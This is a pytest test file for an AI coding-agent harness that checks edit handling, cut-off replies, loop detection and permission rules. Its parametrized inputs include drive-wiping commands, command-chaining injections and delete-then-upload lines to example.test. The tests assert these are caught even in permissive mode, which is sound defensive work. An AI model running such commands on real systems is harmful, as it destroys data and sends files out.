"""Faults that a small model meets often: a cut-off call, spaces that do not match, line ends, long output, summaries."""
import asyncio
import json
import os
import pathlib
import sys
import time

import pytest

from apex_harness.agent import compaction, jobs, permissions
from apex_harness.agent.editing import syntax_note
from apex_harness.agent.client import ChatError, HttpChatClient
from apex_harness.agent.loop import Agent, AgentConfig
from apex_harness.agent.permissions import PermissionEngine
from apex_harness.agent.tools import ToolError, ToolRegistry, _clip
from tests.test_agent_live import Model, reply


def tools(folder, mode="acceptEdits"):
    return ToolRegistry(folder, PermissionEngine(mode))


def test_a_call_cut_off_at_the_length_limit_does_not_run(tmp_path):
    cut = reply(name="write_file", args={"path": "a.py", "content": "x"})
    cut["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"] = '{"path": "a.py", "content": "def f():\\n    ret'
    cut["choices"][0]["finish_reason"] = "length"
    model = Model(cut, reply("done"))
    agent = Agent(model, tmp_path, mode="acceptEdits")
    model.agent = agent
    asyncio.run(agent.run("write it"))
    assert not (tmp_path / "a.py").exists() and "could not be used" in model.seen[1][-1]["content"]


def test_an_edit_keeps_windows_line_ends(tmp_path):
    (tmp_path / "a.txt").write_bytes(b"one\r\ntwo\r\nthree\r\n")
    tools(tmp_path).call("edit_file", {"path": "a.txt", "old": "two\n", "new": "2\n"})
    assert (tmp_path / "a.txt").read_bytes() == b"one\r\n2\r\nthree\r\n"


def test_an_edit_forgives_indentation_when_only_one_place_fits(tmp_path):
    (tmp_path / "a.py").write_text("class A:\n    def f(self):\n        return 1\n", "utf-8")
    tools(tmp_path).call("edit_file", {"path": "a.py", "old": "def f(self):\n    return 1", "new": "def f(self):\n    return 2"})
    assert (tmp_path / "a.py").read_text("utf-8") == "class A:\n    def f(self):\n        return 2\n"


def test_an_edit_that_fits_two_places_is_refused_and_a_miss_shows_the_closest_lines(tmp_path):
    (tmp_path / "a.py").write_text("  x = 1\n    x = 1\n\ndef total(items):\n    return sum(items)\n", "utf-8")
    with pytest.raises(ToolError, match="not found"):
        tools(tmp_path).call("edit_file", {"path": "a.py", "old": "x = 1 ", "new": "x = 2"})
    with pytest.raises(ToolError, match="closest lines"):
        tools(tmp_path).call("edit_file", {"path": "a.py", "old": "def total(item):\n    return 0", "new": "x"})


def test_a_write_that_breaks_the_syntax_says_so(tmp_path):
    out = tools(tmp_path).call("write_file", {"path": "a.py", "content": "def f(:\n"})
    assert "does not parse" in out and "line 1" in out
    assert syntax_note(".json", '{"a": 1}') == "" and syntax_note(".toml", "a = 1\n") == ""


def test_long_command_output_keeps_its_end():
    text = "start\n" + "x" * 30_000 + "\nFAILED test_total"
    assert _clip(text, 1000, ends=True).endswith("FAILED test_total") and _clip(text, 1000, ends=True).startswith("start")


def test_a_summary_keeps_what_the_person_said_later_and_the_changed_files():
    dropped = [{"role": "user", "content": "Use tabs, not spaces."},
               {"role": "assistant", "content": "", "tool_calls": [{"function": {"name": "edit_file", "arguments": '{"path": "src/a.py"}'}}]},
               {"role": "user", "content": "You are not done. The check fails."}]
    kept = compaction._keep(dropped)
    assert "Use tabs" in kept and "src/a.py" in kept and "not done" not in kept
    assert "Use tabs" in compaction._keep([{"role": "user", "content": "[summary of 9 earlier messages]" + kept}])


@pytest.mark.parametrize("command", ["rm -rf /", "rm -rf ~", "rm -fr C:\\", "rmdir /s /q C:\\", "Remove-Item -Recurse -Force C:\\", "format D: /q", "diskpart"])
def test_even_yolo_asks_before_a_whole_drive_is_wiped(command):
    assert permissions.wipes_everything(command)


@pytest.mark.parametrize("command", ["rm -rf build", "rm old.log", "rmdir /s /q dist", "del /q out\\tmp.txt", "Remove-Item -Recurse -Force .\\dist", "git format-patch -1", "echo format"])
def test_ordinary_deletes_are_not_a_wipe(command):
    assert not permissions.wipes_everything(command)


@pytest.mark.parametrize("loop", ["now " * 80, "They gazed. They smiled. " * 20, "- ski (i,i = 2) — no\n" * 20])
def test_a_reply_that_says_the_same_words_again_and_again_is_a_loop(loop):
    from apex_harness.agent.client import repeats_itself

    assert repeats_itself("Here is the answer. " + loop)


@pytest.mark.parametrize("fine", [
    "|---|---|---|---|---|---|---|---|\n| a | b |\n",             # a table line
    "=" * 400,                                                    # a rule without letters
    "very " * 10 + "good.",                                       # short, on purpose
    "".join(f"Step {n}: read file number {n} and note the total.\n" for n in range(40)),
    "```\n" + "x = 0\n" * 100 + "```\nDone.",                       # code is not prose
])
def test_ordinary_text_is_not_a_loop(fine):
    from apex_harness.agent.client import repeats_itself

    assert not repeats_itself(fine)


@pytest.mark.parametrize("windows", [True, False])
def test_an_allowed_command_may_have_signs_inside_its_quotes_only(windows):
    from apex_harness.agent.permissions import chains

    assert not chains('python -c "import csv; print(1 > 0)"', windows)
    for bad in ('python -c "1"; calc', 'python a.py & calc', 'python a.py | sort', 'python a.py > out.txt',
                'python -c "$(calc)"', 'python -c "`calc`"', 'python a.py\ncalc', 'python -c "a & calc', 'echo \\"a; calc'):
        assert chains(bad, windows), bad


def test_cmd_does_not_see_an_escaped_quote_as_sh_does():
    from apex_harness.agent.permissions import chains

    command = 'python -c "print(\\"a&calc\\")"'
    assert chains(command, True) and not chains(command, False)
    assert chains('python x ^"a&calc^"', True) and chains("python x 'a&calc'", True)



PY = f'"{sys.executable}"'


def make(folder, model, **kw):
    agent = Agent(model, folder, approver=lambda request: True, **kw)
    model.agent = agent
    return agent


def calls(*pairs):
    message = {"role": "assistant", "content": "", "tool_calls": [
        {"id": f"c{i}", "type": "function", "function": {"name": name, "arguments": json.dumps(args)}} for i, (name, args) in enumerate(pairs)]}
    return {"choices": [{"message": message}]}


@pytest.mark.parametrize("data", [b"one\r\ntwo\r\n", b"caf\xe9\r\n", b"\x89PNG\r\n\x1a\n\x00\x01"], ids=["crlf", "cp1252", "binary"])
def test_rewind_brings_back_the_same_bytes(tmp_path, data):
    (tmp_path / "a.dat").write_bytes(data)
    registry = tools(tmp_path)
    registry.call("read_file", {"path": "a.dat"}) if b"\0" not in data else registry.seen.add((tmp_path / "a.dat").resolve())
    registry.call("write_file", {"path": "a.dat", "content": "new"})
    registry.rewind()
    assert (tmp_path / "a.dat").read_bytes() == data


@pytest.mark.parametrize("data", [b"name = 'Jos\xe9'\nx = 1\n", "x = 1\n".encode("utf-16"), b"x = 1\n\x00\xff"], ids=["cp1252", "utf16", "binary"])
def test_an_edit_does_not_damage_a_file_that_is_not_utf8(tmp_path, data):
    (tmp_path / "a.py").write_bytes(data)
    with pytest.raises(ToolError, match="UTF-8"):
        tools(tmp_path).call("edit_file", {"path": "a.py", "old": "x = 1", "new": "x = 2"})
    assert (tmp_path / "a.py").read_bytes() == data


@pytest.mark.parametrize("name,args", [("write_file", {"content": "half \ud83d"}), ("edit_file", {"old": "keep", "new": "half \ud83d"})])
def test_half_a_character_does_not_empty_the_file(tmp_path, name, args):
    (tmp_path / "a.txt").write_text("keep me\n", "utf-8")
    registry = tools(tmp_path)
    registry.call("read_file", {"path": "a.txt"})
    registry.call(name, {"path": "a.txt", **args})
    assert (tmp_path / "a.txt").read_text("utf-8").startswith("half ?")


def test_half_a_character_in_a_reply_does_not_end_the_run(tmp_path):
    model = Model(reply(name="bash", args={"command": "echo \ud83d"}), reply("done \ud83d"))
    result = asyncio.run(make(tmp_path, model, session_dir=tmp_path / "s", mode="yolo").run("go \ud83d"))
    assert result["subtype"] == "success"
    json.dumps(result, ensure_ascii=False).encode("utf-8")


@pytest.mark.parametrize("args", ['{"path": "a.txt", "offset": [1]}', '{"path": "a.txt", "limit": {"n": 1}}', '{"path": "a.txt", "offset": 1e999}'])
def test_an_argument_of_the_wrong_type_is_an_error_for_the_model_not_the_end_of_the_run(tmp_path, args):
    (tmp_path / "a.txt").write_text("x", "utf-8")
    bad = reply(name="read_file", args={})
    bad["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"] = args
    model = Model(bad, reply("done"))
    assert asyncio.run(make(tmp_path, model).run("read"))["subtype"] == "success"
    assert model.seen[1][-1]["content"].startswith("ERROR")


def test_the_word_false_does_not_mean_replace_all(tmp_path):
    (tmp_path / "a.txt").write_text("x\nx\n", "utf-8")
    with pytest.raises(ToolError, match="occurs 2 times"):
        tools(tmp_path).call("edit_file", {"path": "a.txt", "old": "x", "new": "y", "replace_all": "false"})
    tools(tmp_path).call("edit_file", {"path": "a.txt", "old": "x", "new": "y", "replace_all": "true"})
    assert (tmp_path / "a.txt").read_text("utf-8") == "y\ny\n"


def test_an_edit_that_changes_nothing_does_not_say_that_it_did(tmp_path):
    (tmp_path / "a.txt").write_text("x\n", "utf-8")
    with pytest.raises(ToolError, match="nothing"):
        tools(tmp_path).call("edit_file", {"path": "a.txt", "old": "x", "new": "x"})


def test_a_file_that_was_never_read_is_not_overwritten(tmp_path):
    (tmp_path / "a.py").write_text("important = 1\n", "utf-8")
    (tmp_path / "empty.txt").write_text("", "utf-8")
    registry = tools(tmp_path)
    with pytest.raises(ToolError, match="read_file"):
        registry.call("write_file", {"path": "a.py", "content": "guess"})
    assert (tmp_path / "a.py").read_text("utf-8") == "important = 1\n"
    registry.call("write_file", {"path": "new.py", "content": "1"})
    registry.call("write_file", {"path": "new.py", "content": "2"})      # its own file: it knows the content
    registry.call("write_file", {"path": "empty.txt", "content": "1"})
    registry.call("read_file", {"path": "a.py"})
    registry.call("write_file", {"path": "a.py", "content": "important = 2\n"})


def test_a_new_run_of_the_same_chat_remembers_what_was_read(tmp_path):
    (tmp_path / "a.txt").write_text("old", "utf-8")
    first = make(tmp_path, Model(reply(name="read_file", args={"path": "a.txt"}), reply("seen")), session_dir=tmp_path / "s")
    asyncio.run(first.run("look"))
    second = make(tmp_path, Model(reply(name="write_file", args={"path": "a.txt", "content": "new"}), reply("done")),
                  session_dir=tmp_path / "s", mode="acceptEdits")
    asyncio.run(second.run("change it", resume=True))
    assert (tmp_path / "a.txt").read_text("utf-8") == "new"


def test_an_overwrite_keeps_windows_line_ends(tmp_path):
    (tmp_path / "a.bat").write_bytes(b"@echo off\r\necho 1\r\n")
    registry = tools(tmp_path)
    registry.call("read_file", {"path": "a.bat"})
    registry.call("write_file", {"path": "a.bat", "content": "@echo off\necho 2\n"})
    assert (tmp_path / "a.bat").read_bytes() == b"@echo off\r\necho 2\r\n"


def test_a_binary_file_is_not_read_as_text_and_utf16_is(tmp_path):
    (tmp_path / "a.bin").write_bytes(b"MZ\x00\x00\x90" * 100)
    (tmp_path / "log.txt").write_bytes("héllo\n".encode("utf-16"))
    with pytest.raises(ToolError, match="binary"):
        tools(tmp_path).call("read_file", {"path": "a.bin"})
    assert tools(tmp_path).call("read_file", {"path": "log.txt"}) == "1\théllo"


def test_a_huge_file_is_not_loaded(tmp_path, monkeypatch):
    from apex_harness.agent import tools as module

    monkeypatch.setattr(module, "MAX_FILE_BYTES", 100)
    (tmp_path / "big.txt").write_text("needle\n" * 100, "utf-8")
    for name, args in (("read_file", {}), ("edit_file", {"old": "needle", "new": "x"}), ("write_file", {"content": "x"})):
        with pytest.raises(ToolError, match="too big"):
            tools(tmp_path).call(name, {"path": "big.txt", **args})
    assert "not searched: big.txt" in tools(tmp_path).call("grep", {"pattern": "needle"})


def test_an_interrupted_run_is_resumed_with_a_result_for_every_call(tmp_path):
    def stop(_args):
        raise asyncio.CancelledError

    from apex_harness.agent.permissions import READ, Risk
    from apex_harness.agent.tools import Tool

    model = Model(calls(("write_file", {"path": "a.txt", "content": "1"}), ("stop", {}), ("glob", {"pattern": "*"})))
    agent = make(tmp_path, model, session_dir=tmp_path / "s", mode="acceptEdits")
    agent.registry.register(Tool("stop", "", {"type": "object"}, stop, lambda _a: Risk(READ)))
    with pytest.raises(asyncio.CancelledError):
        asyncio.run(agent.run("go"))
    again = Model(reply("ok"))
    asyncio.run(make(tmp_path, again, session_dir=tmp_path / "s").run("continue", resume=True))
    sent = again.seen[0]
    results = {m["tool_call_id"]: m["content"] for m in sent if m["role"] == "tool"}
    assert set(results) == {"c0", "c1", "c2"} and "wrote" in results["c0"] and "interrupted" in results["c1"]
    assert [m["role"] for m in sent] == ["system", "user", "assistant", "tool", "tool", "tool", "user"]


def test_stop_during_the_check_ends_the_check(tmp_path):
    check = f'{PY} -c "import time; time.sleep(20); open(\'late\',\'w\')"'
    agent = make(tmp_path, Model(reply("done")), config=AgentConfig(check=check))

    async def stop():
        task = asyncio.create_task(agent.run("go"))
        await asyncio.sleep(1.5)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await task

    start = time.monotonic()
    asyncio.run(stop())
    assert time.monotonic() - start < 12 and not (tmp_path / "late").exists()


def test_a_flood_of_output_is_not_kept_in_memory(tmp_path):
    command = f'{PY} -c "import sys; print(\'first\'); [print(\'x\'*1000) for _ in range(6000)]; print(\'last\', file=sys.stderr); print(\'end\')"'
    done = jobs.run_tree(command, tmp_path, 60)
    assert len(done.stdout) < 3_000_000 and done.stdout.startswith("first") and done.stdout.endswith("end\n") and "last" in done.stderr


def test_command_output_in_utf8_is_not_garbled(tmp_path):
    (tmp_path / "a.py").write_text("import sys\nsys.stdout.buffer.write('café → 東京\\r\\n'.encode('utf-8'))\n", "utf-8")
    assert jobs.run_tree(f"{PY} a.py", tmp_path, 60).stdout == "café → 東京\n"
    assert jobs.run_tree(f'{PY} -c "print(chr(8594))"', tmp_path, 60).stdout == "→\n"


def test_a_message_from_the_person_survives_a_restart(tmp_path):
    again = reply(name="glob", args={"pattern": "*"})
    said = lambda agent: agent.tell("use tabs, not spaces") or again      # noqa: E731
    model = Model(said, again, again, again, again, reply("done"))
    agent = make(tmp_path, model, config=AgentConfig(check=f"{PY} -c \"import sys, os; sys.exit(not os.path.exists('ok'))\""))
    model.steps[-1] = lambda _a: (tmp_path / "ok").write_text("") and None or reply("done")
    asyncio.run(agent.run("fix it"))
    assert any("use tabs" in m["content"] for m in model.seen[-1] if m["role"] == "user")


def test_the_harness_own_notes_are_not_kept_as_the_wishes_of_the_person():
    from apex_harness.agent.loop import CUT_NOTE, EDIT_NOTE, FORMAT_NOTE, LAST_ANSWER

    notes = [{"role": "user", "content": text} for text in (LAST_ANSWER.format(why="is stopped"), FORMAT_NOTE.format(sentence="x"), CUT_NOTE,
                                                           EDIT_NOTE.format(edits="- a"))]
    assert compaction._keep(notes) == ""


def test_a_prompt_that_cannot_be_made_to_fit_ends_at_once(tmp_path):
    asked = []

    async def full(payload):
        asked.append(payload)
        if "tools" in payload:
            raise ChatError("HTTP 400: exceed_context_size_error")
        return reply("summary")

    agent = Agent(full, tmp_path, session_dir=tmp_path / "s")
    for n in range(12):
        state_text = f"message {n} " + "x" * 400
        agent.tell(state_text)
    result = asyncio.run(agent.run("go"))
    assert result["subtype"] == "model_error" and len(asked) <= 6


def test_a_reply_that_is_not_json_is_a_model_error():
    import httpx

    real = httpx.AsyncClient.post

    async def page(self, *args, **kwargs):
        return httpx.Response(200, text="<html>proxy</html>")

    httpx.AsyncClient.post = page
    try:
        with pytest.raises(ChatError):
            asyncio.run(HttpChatClient("http://127.0.0.1:9/v1")({"messages": []}))
    finally:
        httpx.AsyncClient.post = real


def test_a_stream_that_just_ends_is_a_cut_off_reply():
    events = [{"choices": [{"delta": {"tool_calls": [{"index": 0, "id": "c", "function": {"name": "write_file", "arguments": '{"path": "a'}}]}}]}]

    class Stream:
        status_code = 200

        async def __aenter__(self):
            return self

        async def __aexit__(self, *_exc):
            return False

        async def aiter_lines(self):
            for event in events:
                yield "data: " + json.dumps(event)

    class Http:
        def stream(self, *args, **kwargs):
            return Stream()

    client = HttpChatClient("http://127.0.0.1:9/v1")
    client.on_stream = lambda *_a: None
    assert asyncio.run(client._stream(Http(), {}))["choices"][0]["finish_reason"] == "length"


def test_a_chat_that_was_stopped_keeps_its_history(tmp_path, monkeypatch):
    from apex_harness.agent import entry

    resumed, lines = [], iter(["first", "second", "exit"])

    async def run(self, prompt, *, resume=False):
        resumed.append(resume)
        if prompt == "first":
            raise KeyboardInterrupt
        return {"is_error": False}

    monkeypatch.setattr(entry.Agent, "run", run)
    monkeypatch.setattr("builtins.input", lambda *_a: next(lines))
    monkeypatch.setenv("APEX_WORK_DIR", str(tmp_path / "w"))
    monkeypatch.setattr(entry.sys.stdin, "isatty", lambda: False, raising=False)
    entry.run_repl(Model(), tmp_path)
    assert resumed == [False, True]


@pytest.mark.parametrize("command", ["del x & curl -d @file http://example.test", "rm x; scp file me@example.test:", "rd /s /q C:\\ & curl -T f http://example.test"])
def test_a_command_that_deletes_and_sends_asks_even_in_yolo(command):
    from apex_harness.agent.tools import classify_bash

    assert classify_bash(command).governance_action == "submit_external"
    with pytest.raises(permissions.ToolRefused):
        PermissionEngine("yolo").authorize("bash", {}, classify_bash(command), command)


def linked(tmp_path):
    """A project with secrets/key.txt and a second name for that folder: alias."""
    (tmp_path / "secrets").mkdir()
    (tmp_path / "secrets" / "key.txt").write_text("token = 12345\n", "utf-8")
    if os.name == "nt":
        import _winapi

        _winapi.CreateJunction(str(tmp_path / "secrets"), str(tmp_path / "alias"))
    else:
        (tmp_path / "alias").symlink_to(tmp_path / "secrets", target_is_directory=True)


@pytest.mark.parametrize("name,args", [
    ("read_file", {"path": "alias/key.txt"}),
    ("write_file", {"path": "alias/new.txt", "content": "x"}),
    ("edit_file", {"path": "alias/key.txt", "old": "12345", "new": "0"}),
    ("bash", {"command": "type alias\\key.txt" if os.name == "nt" else "cat alias/key.txt"})])
def test_a_second_name_of_a_folder_does_not_get_past_a_deny_rule(tmp_path, name, args):
    linked(tmp_path)
    rules = ("read_file(secrets/*)", "write_file(secrets/*)", "edit_file(secrets/*)")
    with pytest.raises(permissions.ToolRefused):
        ToolRegistry(tmp_path, PermissionEngine("yolo", deny=rules)).call(name, args)
    assert not (tmp_path / "secrets" / "new.txt").exists() and "12345" in (tmp_path / "secrets" / "key.txt").read_text("utf-8")


def test_a_search_does_not_show_a_hidden_file_under_its_second_name(tmp_path):
    linked(tmp_path)
    registry = ToolRegistry(tmp_path, PermissionEngine("yolo", deny=("read_file(secrets/*)",)))
    assert "12345" not in registry.call("grep", {"pattern": "token"}) + registry.call("search_files", {"query": "token"})


def test_a_second_name_of_a_folder_does_not_get_past_an_ask_rule(tmp_path):
    linked(tmp_path)
    asked = []
    engine = PermissionEngine("acceptEdits", ask=("write_file(secrets/*)",), approver=lambda request: not asked.append(request.tool))
    ToolRegistry(tmp_path, engine).call("write_file", {"path": "alias/new.txt", "content": "x"})
    assert asked == ["write_file"]


@pytest.mark.skipif(os.name != "nt", reason="UNC paths are a Windows thing")
@pytest.mark.parametrize("path", ["\\\\host\\share\\x.txt", "//host/share/x.txt", "\\\\?\\UNC\\host\\share\\x.txt"])
def test_a_network_path_is_not_touched_before_a_person_approves_it(tmp_path, monkeypatch, path):
    touched = []
    for method in ("resolve", "stat"):
        real = getattr(pathlib.Path, method)

        def spy(self, *args, _real=real, **kwargs):
            if str(self).startswith("\\\\"):
                touched.append(str(self))
                raise OSError("no network in a test")
            return _real(self, *args, **kwargs)

        monkeypatch.setattr(pathlib.Path, method, spy)
    registry = ToolRegistry(tmp_path, PermissionEngine("dontAsk"))
    for name, args in (("write_file", {"content": "x"}), ("edit_file", {"old": "a", "new": "b"}), ("read_file", {})):
        with pytest.raises((permissions.ToolRefused, ToolError)):
            registry.call(name, {"path": path, **args})
    assert touched == []


def nested(tmp_path):
    (tmp_path / "shop").mkdir()
    (tmp_path / "shop" / "invoice.py").write_text("total = 0\n", "utf-8")


def as_git_bash(path):
    text = path.as_posix()
    return f"/{text[0].lower()}{text[2:]}" if os.name == "nt" else text


def test_an_absolute_path_inside_the_folder_is_accepted(tmp_path):
    nested(tmp_path)
    registry = tools(tmp_path.resolve())
    for path in (str(tmp_path.resolve() / "shop" / "invoice.py"), as_git_bash(tmp_path.resolve() / "shop" / "invoice.py")):
        assert "total = 0" in registry.call("read_file", {"path": path})
        assert "shop/invoice.py:1:total" in registry.call("grep", {"pattern": "total", "path": path})


def test_an_absolute_path_outside_stays_refused_and_a_deny_rule_still_applies(tmp_path):
    (tmp_path / "work" / "secrets").mkdir(parents=True)
    (tmp_path / "work" / "secrets" / "key.txt").write_text("12345", "utf-8")
    (tmp_path / "outside.txt").write_text("12345", "utf-8")
    registry = ToolRegistry(tmp_path / "work", PermissionEngine("yolo", deny=("read_file(secrets/*)",)))
    for name in ("read_file", "grep"):
        with pytest.raises(ToolError, match="outside"):
            registry.call(name, {"path": str(tmp_path / "outside.txt"), "pattern": "1"})
    with pytest.raises(permissions.ToolRefused):
        registry.call("read_file", {"path": str(tmp_path / "work" / "secrets" / "key.txt")})
    assert "12345" not in registry.call("grep", {"path": str(tmp_path / "work" / "secrets" / "key.txt"), "pattern": "1"})


@pytest.mark.parametrize("path", ["shop/invoive.py", "invoice.py", "/workspace/shop/invoice.py"])
def test_a_wrong_file_name_gets_the_closest_names(tmp_path, path):
    nested(tmp_path)
    with pytest.raises(ToolError, match="similar name: shop/invoice.py"):
        tools(tmp_path).call("read_file", {"path": path})


def test_a_hidden_file_is_not_named_as_a_close_match(tmp_path):
    nested(tmp_path)
    with pytest.raises(ToolError) as caught:
        ToolRegistry(tmp_path, PermissionEngine("yolo", deny=("read_file(shop/*)",))).call("read_file", {"path": "invoice.py"})
    assert "shop" not in str(caught.value)


def folder_of(tmp_path, count):
    for n in range(count):
        (tmp_path / f"f{n}.txt").write_text(f"file {n}\n", "utf-8")


def test_a_cycle_of_reads_is_stopped(tmp_path):
    folder_of(tmp_path, 4)
    model = Model(*[reply(name="read_file", args={"path": f"f{n % 4}.txt"}) for n in range(12)], reply("I cannot find it."))
    result = asyncio.run(make(tmp_path, model).run("find it"))
    assert result["subtype"] == "repeated_call" and result["num_turns"] == 11      # the third round
    assert "already made exactly this call" in [m for m in model.seen[9] if m["role"] == "tool"][-1]["content"]


def test_a_test_run_after_each_new_edit_is_not_a_cycle(tmp_path):
    steps = []
    for n in range(5):
        steps += [reply(name="write_file", args={"path": "a.txt", "content": f"try {n}"}), reply(name="glob", args={"pattern": "*.txt"}),
                  reply(name="grep", args={"pattern": "zzz"})]
    model = Model(*steps, reply("done"))
    assert asyncio.run(make(tmp_path, model, mode="acceptEdits").run("go"))["subtype"] == "success"


def cut_reply(text="", **call):
    out = reply(text, **call)
    out["choices"][0]["finish_reason"] = "length"
    return out


def test_an_answer_that_was_cut_off_is_continued_and_joined(tmp_path):
    model = Model(cut_reply("The total of the three "), cut_reply("files is "), reply("42."))
    assert asyncio.run(make(tmp_path, model).run("total?"))["result"] == "The total of the three files is 42."
    assert "Continue" in model.seen[1][-1]["content"]


def test_a_reply_that_is_cut_off_again_and_again_is_not_a_success(tmp_path):
    model = Model(*[cut_reply(f"part {n} ") for n in range(9)])
    result = asyncio.run(make(tmp_path, model).run("tell me"))
    assert result["subtype"] == "reply_cut_off" and result["is_error"] and result["answer"].startswith("part 0 part 1")


def test_a_cut_off_call_is_told_to_write_smaller_parts(tmp_path):
    cut = cut_reply(name="write_file", args={})
    cut["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"] = '{"path": "a.py", "content": "def f('
    model = Model(cut, reply("done"))
    asyncio.run(make(tmp_path, model, mode="acceptEdits").run("write it"))
    assert "smaller parts" in model.seen[1][-1]["content"]


@pytest.mark.parametrize("text", ['<tool_call>\n{"name": "glob", "arguments": {"pattern": "*"}}\n</tool_call>',
                                  "I will look.\n<function=glob>\n<parameter=pattern>*</parameter>\n</function>"])
def test_a_call_written_as_text_is_not_an_answer(tmp_path, text):
    model = Model(reply(text), reply("done"))
    result = asyncio.run(make(tmp_path, model).run("look"))
    assert result["result"] == "done" and "was not run" in model.seen[1][-1]["content"]


def test_an_answer_about_tool_call_tags_is_an_answer(tmp_path):
    text = "The parser looks for `<tool_call>` tags:\n```\n<tool_call>\n```"
    assert asyncio.run(make(tmp_path, Model(reply(text))).run("how?"))["result"] == text


def test_the_model_hears_of_a_failed_edit_before_it_says_done(tmp_path):
    (tmp_path / "a.py").write_text("x = 1\n", "utf-8")
    model = Model(reply(name="edit_file", args={"path": "a.py", "old": "y = 1", "new": "y = 2"}), reply("Changed."), reply("It is not changed."))
    result = asyncio.run(make(tmp_path, model, mode="acceptEdits").run("change it"))
    assert "never landed" in model.seen[2][-1]["content"] and "a.py" in model.seen[2][-1]["content"]
    assert result["result"].startswith("It is not changed.") and "a.py" in result["result"].split("changed.")[1]


def test_an_edit_that_landed_later_is_not_mentioned(tmp_path):
    (tmp_path / "a.py").write_text("x = 1\n", "utf-8")
    model = Model(reply(name="edit_file", args={"path": "a.py", "old": "y = 1", "new": "y = 2"}),
                  reply(name="edit_file", args={"path": "./a.py", "old": "x = 1", "new": "x = 2"}), reply("Changed."))
    assert asyncio.run(make(tmp_path, model, mode="acceptEdits").run("change it"))["result"] == "Changed."


def test_old_written_text_is_shortened_and_no_note_invites_a_repeat(tmp_path):
    from apex_harness import router

    history = [{"role": "system", "content": "s"}, {"role": "user", "content": "goal"}]
    for n in range(5):
        history += [calls(("write_file", {"path": f"f{n}.py", "content": "y = 1\n" * 700}))["choices"][0]["message"],
                    {"role": "tool", "tool_call_id": "c0", "content": "z" * 500}]
    out, dropped = compaction.drop_old_outputs(history, 3000)
    old, new = (json.loads(m["tool_calls"][0]["function"]["arguments"]) for m in (out[2], out[10]))
    assert dropped and old["path"] == "f0.py" and len(old["content"]) < 400 and new["content"] == "y = 1\n" * 700
    assert router.estimate_tokens(out) < router.estimate_tokens(history) * 0.6
    assert not any("repeat the call" in m.get("content", "") for m in out)
    with pytest.raises(ToolError, match="left out"):      # the model must not write the note into a file
        tools(tmp_path).call("write_file", {"path": "g.py", "content": old["content"]})


def test_a_write_without_a_path_does_not_break_rewind(tmp_path):
    registry = tools(tmp_path)
    registry.call("write_file", {"path": "a.txt", "content": "1"})
    with pytest.raises(ToolError, match="folder"):
        registry.call("write_file", {"content": "x"})
    assert registry.rewind(2) and not (tmp_path / "a.txt").exists()


def test_rules_see_the_absolute_form_of_a_path_as_the_path_in_the_folder(tmp_path):
    nested(tmp_path)
    real = tmp_path.resolve() / "shop" / "invoice.py"
    for rule in ("read_file(shop/invoice.py)", f"read_file({real.parent.as_posix()}/*)"):
        registry = ToolRegistry(tmp_path, PermissionEngine("yolo", deny=(rule,)))
        for path in (str(real), as_git_bash(real)):
            with pytest.raises(permissions.ToolRefused):
                registry.call("read_file", {"path": path})
    ToolRegistry(tmp_path, PermissionEngine("dontAsk", allow=("write_file(shop/*)",))).call("write_file", {"path": str(real.parent / "new.py"), "content": "1"})
    assert "shop/invoice.py" in tools(tmp_path).call("glob", {"pattern": f"{real.parent.as_posix()}/*.py"})


def test_text_arguments_take_the_types_of_the_schema(tmp_path):
    from apex_harness.agent.permissions import READ, Risk
    from apex_harness.agent.tools import Tool

    got = []
    registry = tools(tmp_path)
    schema = {"type": "object", "properties": {"n": {"type": "integer"}, "f": {"type": "number"}, "b": {"type": "boolean"}, "s": {"type": "string"}}}
    registry.register(Tool("probe", "", schema, lambda a: got.append(a) or "ok", lambda _a: Risk(READ)))
    registry.call("probe", {"n": "3", "f": "1.5", "b": "False", "s": "false", "x": "7"})
    assert got == [{"n": 3, "f": 1.5, "b": False, "s": "false", "x": "7"}]


def test_a_dropped_request_is_tried_again(tmp_path, monkeypatch):
    from apex_harness.agent import loop

    monkeypatch.setattr(loop, "RETRY_WAITS", (0, 0), raising=False)
    seen = []

    def flaky(fails, retry):
        async def client(_payload):
            seen.append(1)
            if len(seen) <= fails:
                error = ChatError("ReadError")
                error.retry = retry
                raise error
            return reply("done")

        return client

    assert asyncio.run(Agent(flaky(2, True), tmp_path).run("go"))["result"] == "done" and len(seen) == 3
    for fails, retry, asked in ((3, True, 3), (1, False, 1)):
        seen.clear()
        assert asyncio.run(Agent(flaky(fails, retry), tmp_path).run("go"))["subtype"] == "model_error" and len(seen) == asked


@pytest.mark.parametrize("status,retry", [(503, True), (429, True), (400, False), (401, False), (0, True)])
def test_the_client_says_which_failures_are_worth_a_second_try(monkeypatch, status, retry):
    import httpx

    async def post(self, *args, **kwargs):
        if not status:
            raise httpx.ConnectError("refused")
        return httpx.Response(status, text="x")

    monkeypatch.setattr(httpx.AsyncClient, "post", post)
    with pytest.raises(ChatError) as caught:
        asyncio.run(HttpChatClient("http://127.0.0.1:9/v1")({"messages": []}))
    assert getattr(caught.value, "retry", False) is retry


def test_a_command_that_times_out_keeps_what_it_printed(tmp_path):
    (tmp_path / "slow.py").write_text("import time\nprint('step 1 done', flush=True)\ntime.sleep(30)\n", "utf-8")
    with pytest.raises(ToolError, match="(?s)timed out.*background.*step 1 done"):
        tools(tmp_path, "yolo").call("bash", {"command": f"{PY} slow.py", "timeout": 3})


def test_a_cut_read_says_where_to_read_on(tmp_path):
    (tmp_path / "long.txt").write_text("".join(f"line {n}\n" for n in range(1, 400)), "utf-8")
    registry = tools(tmp_path)
    registry.output_chars = 300
    first = registry.call("read_file", {"path": "long.txt"})
    offset = int(first.rsplit("offset=", 1)[1].split("]")[0])
    assert first.splitlines()[-2] == f"{offset}\tline {offset}"
    assert registry.call("read_file", {"path": "long.txt", "offset": offset}).startswith(f"{offset + 1}\tline {offset + 1}\n")


def test_the_tool_schemas_count_toward_the_window(tmp_path):
    from apex_harness.agent.permissions import READ, Risk
    from apex_harness.agent.tools import Tool

    for n in range(6):
        (tmp_path / f"f{n}.txt").write_text(f"{n}" * 2000, "utf-8")
    model = Model(*[reply(name="read_file", args={"path": f"f{n}.txt"}) for n in range(6)], reply("done"))
    agent = make(tmp_path, model, config=AgentConfig(compact_tokens=5000))      # the messages alone stay below this
    agent.registry.register(Tool("big", "x" * 8000, {"type": "object"}, lambda _a: "", lambda _a: Risk(READ)))
    asyncio.run(agent.run("read them"))
    assert any(event["type"] == "outputs_dropped" for event in agent.events)


